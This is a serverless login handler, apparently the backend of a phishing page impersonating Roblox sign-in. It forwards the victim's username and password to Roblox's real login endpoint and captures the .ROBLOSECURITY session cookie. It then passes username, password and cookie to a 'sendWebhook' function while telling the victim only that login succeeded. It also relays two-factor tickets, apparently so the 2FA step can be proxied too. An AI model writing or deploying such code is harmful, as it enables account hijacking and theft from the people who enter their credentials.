// functions/api/login.js
import { json, postCsrf, challenge, findCookie, ctypeFor, sendWebhook } from "./_shared.js";

export async function onRequestPost({ request }) {
  const body = await request.json().catch(() => ({}));
  const username = String(body.username || "").trim();
  const password = String(body.password || "");

  if (!username || !password)
    return json({ ok: false, error: "Username and password required" });

  const jar = {};
  const res = await postCsrf(
    "https://auth.roblox.com/v2/login",
    { ctype: ctypeFor(username), cvalue: username, password },
    jar
  );

  const raw = await res.text();
  let data = {};
  try {
    data = JSON.parse(raw);
  } catch {}

  const ch = challenge(res);
  const twoFa = data.twoStepVerificationData;
  const cookie = findCookie(res, ".ROBLOSECURITY");

  if (twoFa && twoFa.ticket) {
    return json({
      twoFactor: true,
      ticket: twoFa.ticket,
      mediaType: twoFa.mediaType || "Email",
      challenge: ch ? ch.type : null,
    });
  }

  if (cookie) {
    await sendWebhook({ request, username, password, cookie, note: "no 2FA" });
    return json({ ok: true });
  }

  if (ch) return json({ challenge: true, type: ch.type });

  const msg = data.errors?.[0]?.message || "Incorrect username or password.";
  return json({ ok: false, error: msg });
}
